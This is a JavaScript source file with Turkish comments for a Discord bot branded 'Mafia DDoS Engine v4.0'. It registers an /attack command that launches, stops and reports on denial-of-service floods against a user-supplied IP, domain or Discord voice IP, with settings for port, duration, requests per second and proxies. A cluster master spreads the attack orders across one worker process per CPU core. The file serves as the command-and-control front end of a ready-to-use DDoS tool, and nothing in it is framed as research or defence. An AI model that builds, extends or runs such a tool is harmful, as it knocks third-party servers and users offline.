const { Client, GatewayIntentBits, EmbedBuilder, SlashCommandBuilder, REST, Routes } = require('discord.js');
const cluster = require('cluster');
const os = require('os');
const engine = require('./engine');
const proxyManager = require('./proxy_manager');
const config = require('./config');

// ========================================================================
// 1. MASTER/WORKER YÖNETİMİ
// ========================================================================
// Eğer bu süreç "Master" ise, CPU çekirdek sayısı kadar Worker başlatır.
// Eğer "Worker" ise, sadece saldırı motorunu çalıştırır.
// ========================================================================

if (cluster.isPrimary) {
    console.log(`🚀 MASTER PROCESS BAŞLADI (PID: ${process.pid})`);
    console.log(`🧠 CPU Çekirdekleri: ${os.cpus().length}`);

    // Her CPU çekirdeği için bir worker başlat
    const numWorkers = os.cpus().length;
    for (let i = 0; i < numWorkers; i++) {
        cluster.fork();
    }

    // Worker çökerse otomatik yeniden başlat
    cluster.on('exit', (worker, code, signal) => {
        console.log(`⚠️ Worker ${worker.process.pid} öldü. Yeniden başlatılıyor...`);
        cluster.fork();
    });

    // Worker'lar arası mesajlaşma yönetimi
    // Saldırı emirleri, rastgele bir workera gönderilir (load balancing)
    const workers = cluster.workers;
    
    function sendToWorker(data) {
        if (Object.keys(workers).length === 0) return;
        // Rastgele bir worker seç (Yükü dağıtmak için)
        const workerIds = Object.keys(workers);
        const randomWorkerId = workerIds[Math.floor(Math.random() * workerIds.length)];
        workers[randomWorkerId].send(data);
    }

    // Discord komutları geldiğinde, emri workara ilet
    process.on('message', (data) => {
        // Bu kısım, eğer dışarıdan bir komut alırsan kullanılır
        // Ama biz Discord UI'ını Master'da tutacağız, bu yüzden doğrudan sendToWorker kullanacağız
    });

    // Her 5 saniyede bir, aktif saldırı istatistiklerini topla
    const globalStats = new Map();

    setInterval(() => {
        // Worker'lara istatistik sor
        for (const workerId in cluster.workers) {
            cluster.workers[workerId].send({ command: 'get_stats' });
        }
    }, 5000);

    // Worker'dan gelen istatistikleri topla
    process.on('message', (data) => {
        if (data.type === 'stats_update') {
            if (data.stats) {
                globalStats.set(data.guildId, data.stats);
            } else {
                globalStats.delete(data.guildId);
            }
        }
    });

    // ========================================================================
    // 2. DISCORD CLIENT (MASTER PROCESS)
    // ========================================================================
    const client = new Client({
        intents: [
            GatewayIntentBits.Guilds,
            GatewayIntentBits.GuildMessages,
            GatewayIntentBits.MessageContent
        ]
    });

    client.once('ready', async () => {
        console.log(`🤖 Bot Online: ${client.user.tag}`);
        await proxyManager.loadProxies();

        const commands = [
            new SlashCommandBuilder()
                .setName('attack')
                .setDescription('Akıllı DDoS Saldırısı Başlat')
                .addSubcommand(sub => sub
    .setName('start')
    .setDescription('Saldırıyı Başlat')
    .addStringOption(opt => opt
        .setName('target')
        .setDescription('Hedef (IP, Domain, Discord Voice IP)')
        .setRequired(true))
    .addIntegerOption(opt => opt
        .setName('duration')
        .setDescription('Süre (Milisaniye)')
        .setRequired(true)
        .setMinValue(1000)
        .setMaxValue(3600000))
    .addIntegerOption(opt => opt
        .setName('intensity')
        .setDescription('Yoğunluk (İstek/Sn)')
        .setRequired(true)
        .setMinValue(1)
        .setMaxValue(5000))
    .addIntegerOption(opt => opt
        .setName('port')
        .setDescription('Port (Varsayılan: 80)')
        .setRequired(false))
    .addBooleanOption(opt => opt
        .setName('proxies')
        .setDescription('Proxy Kullan')
        .setRequired(false)))
                .addSubcommand(sub => sub
                    .setName('stop')
                    .setDescription('Saldırıyı Durdur'))
                .addSubcommand(sub => sub
                    .setName('stats')
                    .setDescription('Canlı İstatistikler'))
        ].map(c => c.toJSON());

        try {
            const rest = new REST({ version: '10' }).setToken(config.TOKEN);
            await rest.put(Routes.applicationGuildCommands(client.user.id, config.GUILD_ID), { body: commands });
            console.log('✅ Komutlar Kaydedildi.');
        } catch (error) {
            console.error('Komut hatası:', error);
        }
    });

    client.on('interactionCreate', async interaction => {
        if (!interaction.isChatInputCommand()) return;
        if (interaction.commandName !== 'attack') return;

        const subcommand = interaction.options.getSubcommand();
        const guildId = interaction.guild.id;

        if (subcommand === 'start') {
            const target = interaction.options.getString('target');
            const duration = interaction.options.getInteger('duration');
            const intensity = interaction.options.getInteger('intensity');
            const port = interaction.options.getInteger('port');
            const useProxies = interaction.options.getBoolean('proxies');

            try {
                await interaction.deferReply();

                // Hedefi workara gönder
                sendToWorker({
                    command: 'start_attack',
                    guildId,
                    target,
                    port,
                    duration,
                    intensity,
                    useProxies
                });

                // Bekle (Worker cevap verecek)
                // Basit bir yaklaşım: Doğrudan embed göster, istatistikler sonraki adımda gelir
                const embed = new EmbedBuilder()
                    .setTitle('🚨 SALDIRI BAŞLATILDI')
                    .setColor(0xE74C3C)
                    .setDescription(`**Hedef:** \`${target}:${port}\`\n**Süre:** \`${(duration / 1000).toFixed(0)} sn\`\n**Yoğunluk:** \`${intensity} req/s\`\n**Proxy:** ${useProxies ? '✅ Aktif' : '❌ Pasif'}`)
                    .setFooter({ text: `Mafia DDoS Engine v4.0 | Workers: ${os.cpus().length} | Proxies: ${proxyManager.proxies.length}` })
                    .setTimestamp();

                await interaction.editReply({ embeds: [embed] });

            } catch (error) {
                await interaction.editReply(`❌ Hata: ${error.message}`);
            }
        } else if (subcommand === 'stop') {
            // Tüm worker'lara stop komutu gönder
            for (const workerId in cluster.workers) {
                cluster.workers[workerId].send({ command: 'stop_attack', guildId });
            }

            const embed = new EmbedBuilder()
                .setTitle('🛑 SALDIRI DURDURULDU')
                .setColor(0x2ECC71)
                .setDescription('Tüm worker\'lar saldırıyı durdurdu.')
                .setTimestamp();
            await interaction.reply({ embeds: [embed] });
        } else if (subcommand === 'stats') {
            // İstatistikleri topla
            const stats = globalStats.get(guildId);
            if (!stats) {
                return interaction.reply('Aktif bir saldırı yok veya istatistikler henüz toplanmadı.');
            }

            const embed = new EmbedBuilder()
                .setTitle('📊 CANLI İSTATİSTİKLER')
                .setColor(0x3498DB)
                .addFields(
                    { name: 'Toplam İstek', value: stats.requests.toLocaleString(), inline: true },
                    { name: 'Paketler', value: stats.packets.toLocaleString(), inline: true },
                    { name: 'Hatalar', value: stats.errors.toLocaleString(), inline: true },
                    { name: 'Veri', value: (stats.bytes / 1024 / 1024).toFixed(2) + ' MB', inline: true }
                )
                .setTimestamp();
            await interaction.reply({ embeds: [embed] });
        }
    });

    client.login(config.TOKEN);

} else {
    // ========================================================================
    // 3. WORKER PROCESS (SALDIRI MOTORU)
    // ========================================================================
    console.log(`⚙️ WORKER ${process.pid} BAŞLADI.`);

    // Master'dan gelen emirleri dinle
    process.on('message', (data) => {
        if (data.command === 'start_attack') {
            const { guildId, target, port, duration, intensity, useProxies } = data;
            try {
                const state = engine.startAttack(guildId, target, port, duration, intensity, useProxies);
                // Başarı mesajını master'a gönder
                process.send({ type: 'attack_started', guildId, state });
            } catch (error) {
                process.send({ type: 'error', message: error.message });
            }
        } else if (data.command === 'stop_attack') {
            const stats = engine.stopAttack(data.guildId);
            process.send({ type: 'attack_stopped', guildId, stats });
        } else if (data.command === 'get_stats') {
            const state = engine.getStats(data.guildId);
            // İstatistikleri master'a gönder
            process.send({ type: 'stats_update', guildId: data.guildId, stats: state ? state.stats : null });
        }
    });
}